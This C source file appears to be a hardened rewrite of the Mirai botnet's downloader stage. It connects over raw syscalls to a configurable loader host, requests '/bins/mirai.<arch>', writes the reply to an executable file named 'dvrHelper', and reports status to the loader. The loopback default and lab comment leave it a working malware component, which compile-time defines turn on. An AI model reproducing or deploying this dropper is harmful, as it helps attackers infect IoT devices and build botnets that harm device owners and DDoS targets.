#include <sys/types.h>
#include <sys/syscall.h>
#include <fcntl.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <stdint.h>
#include <unistd.h>

long syscall(long number, ...);

/*
 * Download host/port are compile-time configuration shared with the loader.
 * Both default to loopback so a fresh build is inert outside an isolated lab.
 */
#ifndef MIRAI_LOADER_ADDR
#define MIRAI_LOADER_ADDR "127.0.0.1"
#endif
#ifndef MIRAI_LOADER_PORT
#define MIRAI_LOADER_PORT 8080
#endif
#ifndef BOT_ARCH
#error "BOT_ARCH must be defined (for example -DBOT_ARCH=\"x86\")"
#endif
#ifndef MIRAI_DLR_MAX_BYTES
#define MIRAI_DLR_MAX_BYTES (16 * 1024 * 1024)
#endif

#if (MIRAI_LOADER_PORT) < 1 || (MIRAI_LOADER_PORT) > 65535
#error "MIRAI_LOADER_PORT must be in the range 1..65535"
#endif

#define EXEC_MSG            "MIRAI\n"
#define EXEC_MSG_LEN        (sizeof(EXEC_MSG) - 1)
#define DOWNLOAD_MSG        "FIN\n"
#define DOWNLOAD_MSG_LEN    (sizeof(DOWNLOAD_MSG) - 1)

#define STDIN   0
#define STDOUT  1
#define STDERR  2
#define MAX_HEADER_BYTES 8192

#if defined(__BYTE_ORDER__) && defined(__ORDER_BIG_ENDIAN__)
#if __BYTE_ORDER__ == __ORDER_BIG_ENDIAN__
#define MIRAI_DLR_BIG_ENDIAN 1
#endif
#elif defined(BYTE_ORDER) && defined(BIG_ENDIAN) && defined(LITTLE_ENDIAN)
#if BYTE_ORDER == BIG_ENDIAN
#define MIRAI_DLR_BIG_ENDIAN 1
#endif
#else
#error "Fix byteorder"
#endif

#ifdef __ARM_EABI__
#define SCN(n) ((n) & 0xfffff)
#else
#define SCN(n) (n)
#endif

static int xsocket(int domain, int type, int protocol);
static int xwrite(int fd, const void *buf, int len);
static int xread(int fd, void *buf, int len);
static int xconnect(int fd, struct sockaddr_in *addr, int len);
static int xopen(const char *path, int flags, int mode);
static int xclose(int fd);
static void x__exit(int code) __attribute__((noreturn));

#define socket xsocket
#define write xwrite
#define read xread
#define connect xconnect
#define open xopen
#define close xclose
#define __exit x__exit

static int sstrlen(const char *str)
{
    int c = 0;

    while (*str++ != '\0')
        c++;
    return c;
}

static uint16_t htons16(uint16_t value)
{
#ifdef MIRAI_DLR_BIG_ENDIAN
    return value;
#else
    return (uint16_t)((value >> 8) | (value << 8));
#endif
}

static uint32_t htonl32(uint32_t value)
{
#ifdef MIRAI_DLR_BIG_ENDIAN
    return value;
#else
    return ((value & 0x000000ffu) << 24) |
           ((value & 0x0000ff00u) << 8) |
           ((value & 0x00ff0000u) >> 8) |
           ((value & 0xff000000u) >> 24);
#endif
}

static uint32_t utils_inet_addr(unsigned char one, unsigned char two,
                                unsigned char three, unsigned char four)
{
    uint32_t ip = ((uint32_t)one << 24) | ((uint32_t)two << 16) |
                  ((uint32_t)three << 8) | (uint32_t)four;

    return htonl32(ip);
}

/* Strict dotted-quad parser; no libc resolver is required in the dropper. */
static int parse_ipv4(const char *s, uint32_t *out)
{
    unsigned int parts[4];
    int count = 0, digits = 0;
    unsigned int value = 0;

    if (s == NULL || out == NULL)
        return 0;

    for (;;)
    {
        char c = *s++;

        if (c >= '0' && c <= '9')
        {
            if (++digits > 3)
                return 0;
            value = value * 10u + (unsigned int)(c - '0');
            if (value > 255u)
                return 0;
        }
        else if (c == '.' || c == '\0')
        {
            if (digits == 0 || count >= 4)
                return 0;
            parts[count++] = value;
            value = 0;
            digits = 0;
            if (c == '\0')
                break;
            if (count == 4)
                return 0;
        }
        else
            return 0;
    }

    if (count != 4)
        return 0;
    *out = utils_inet_addr((unsigned char)parts[0], (unsigned char)parts[1],
                           (unsigned char)parts[2], (unsigned char)parts[3]);
    return 1;
}

static int arch_name_ok(const char *s)
{
    int n = 0;

    if (s == NULL)
        return 0;
    for (; *s != '\0'; s++)
    {
        char c = *s;

        if (!((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
              (c >= '0' && c <= '9') || c == '_' || c == '-'))
            return 0;
        if (++n > 15)
            return 0;
    }
    return n > 0;
}

static int write_full(int fd, const void *buf, int len)
{
    const char *ptr = (const char *)buf;

    while (len > 0)
    {
        int ret = write(fd, ptr, len);
        if (ret <= 0)
            return -1;
        ptr += ret;
        len -= ret;
    }
    return 0;
}

static int response_ok(const char *line)
{
    /* Require an HTTP success response: "HTTP/x.y 200 ..." */
    if (line[0] != 'H' || line[1] != 'T' || line[2] != 'T' || line[3] != 'P' ||
        line[4] != '/' || line[8] != ' ' || line[9] != '2' ||
        line[10] != '0' || line[11] != '0')
        return 0;
    return 1;
}

static void __attribute__((noreturn)) run(void)
{
    char recvbuf[128];
    char first_line[64];
    struct sockaddr_in addr;
    uint32_t server_ip;
    int sfd = -1, ffd = -1;
    int ret, header_bytes = 0, first_line_len = 0, total_bytes = 0;
    int first_line_done = 0;
    unsigned int header_parser = 0;
    static const char req_prefix[] = "GET /bins/mirai.";
    static const char req_suffix[] = " HTTP/1.0\r\nConnection: close\r\n\r\n";

    if (!parse_ipv4(MIRAI_LOADER_ADDR, &server_ip) || !arch_name_ok(BOT_ARCH))
        __exit(1);

    write(STDOUT, EXEC_MSG, (int)EXEC_MSG_LEN);

    sfd = socket(AF_INET, SOCK_STREAM, 0);
    if (sfd == -1)
        __exit(1);

    addr.sin_family = AF_INET;
    addr.sin_port = htons16((uint16_t)MIRAI_LOADER_PORT);
    addr.sin_addr.s_addr = server_ip;

    if ((ret = connect(sfd, &addr, sizeof(struct sockaddr_in))) < 0)
    {
        close(sfd);
        write(STDOUT, "NIF\n", 4);
        __exit(2);
    }

    if (write_full(sfd, req_prefix, (int)(sizeof(req_prefix) - 1)) != 0 ||
        write_full(sfd, BOT_ARCH, sstrlen(BOT_ARCH)) != 0 ||
        write_full(sfd, req_suffix, (int)(sizeof(req_suffix) - 1)) != 0)
    {
        close(sfd);
        __exit(3);
    }

    while (header_parser != 0x0d0a0d0au)
    {
        char ch = 0;

        ret = read(sfd, &ch, 1);
        if (ret != 1)
        {
            close(sfd);
            __exit(4);
        }
        if (++header_bytes > MAX_HEADER_BYTES)
        {
            close(sfd);
            __exit(4);
        }
        if (!first_line_done)
        {
            if (ch == '\n')
            {
                first_line[first_line_len] = '\0';
                first_line_done = 1;
            }
            else if (ch != '\r')
            {
                if (first_line_len >= (int)sizeof(first_line) - 1)
                {
                    close(sfd);
                    __exit(4);
                }
                first_line[first_line_len++] = ch;
            }
        }
        header_parser = (header_parser << 8) | (unsigned char)ch;
    }

    if (!first_line_done || first_line_len < 12 || !response_ok(first_line))
    {
        close(sfd);
        __exit(4);
    }

    ffd = open("dvrHelper", O_WRONLY | O_CREAT | O_TRUNC, 0777);
    if (ffd == -1)
    {
        close(sfd);
        __exit(1);
    }

    for (;;)
    {
        ret = read(sfd, recvbuf, (int)sizeof(recvbuf));
        if (ret == 0)
            break;
        if (ret < 0)
        {
            close(sfd);
            close(ffd);
            __exit(6);
        }
        if (ret > MIRAI_DLR_MAX_BYTES - total_bytes)
        {
            close(sfd);
            close(ffd);
            __exit(7);
        }
        if (write_full(ffd, recvbuf, ret) != 0)
        {
            close(sfd);
            close(ffd);
            __exit(6);
        }
        total_bytes += ret;
    }

    close(sfd);
    if (close(ffd) < 0)
        __exit(6);
    if (total_bytes == 0)
        __exit(6);

    write_full(STDOUT, DOWNLOAD_MSG, (int)DOWNLOAD_MSG_LEN);
    __exit(5);
}

void __start(void)
{
#if defined(MIPS) || defined(MIPSEL)
    __asm__(
        ".set noreorder\n"
        "move $0, $31\n"
        "bal 10f\n"
        "nop\n"
        "10:\n.cpload $31\n"
        "move $31, $0\n"
        ".set reorder\n"
    );
#endif
    run();
}

static int xsocket(int domain, int type, int protocol)
{
#if defined(__NR_socketcall)
    struct {
        int domain, type, protocol;
    } socketcall;

    socketcall.domain = domain;
    socketcall.type = type;
    socketcall.protocol = protocol;
    /* 1 == SYS_SOCKET */
    return syscall(SCN(SYS_socketcall), 1, &socketcall);
#else
    return syscall(SCN(SYS_socket), domain, type, protocol);
#endif
}

static int xread(int fd, void *buf, int len)
{
    return syscall(SCN(SYS_read), fd, buf, len);
}

static int xwrite(int fd, const void *buf, int len)
{
    return syscall(SCN(SYS_write), fd, buf, len);
}

static int xconnect(int fd, struct sockaddr_in *addr, int len)
{
#if defined(__NR_socketcall)
    struct {
        int fd;
        struct sockaddr_in *addr;
        int len;
    } socketcall;

    socketcall.fd = fd;
    socketcall.addr = addr;
    socketcall.len = len;
    /* 3 == SYS_CONNECT */
    return syscall(SCN(SYS_socketcall), 3, &socketcall);
#else
    return syscall(SCN(SYS_connect), fd, addr, len);
#endif
}

static int xopen(const char *path, int flags, int mode)
{
    return syscall(SCN(SYS_open), path, flags, mode);
}

static int xclose(int fd)
{
    return syscall(SCN(SYS_close), fd);
}

static void x__exit(int code)
{
    syscall(SCN(SYS_exit), code);
    for (;;)
        ;
}
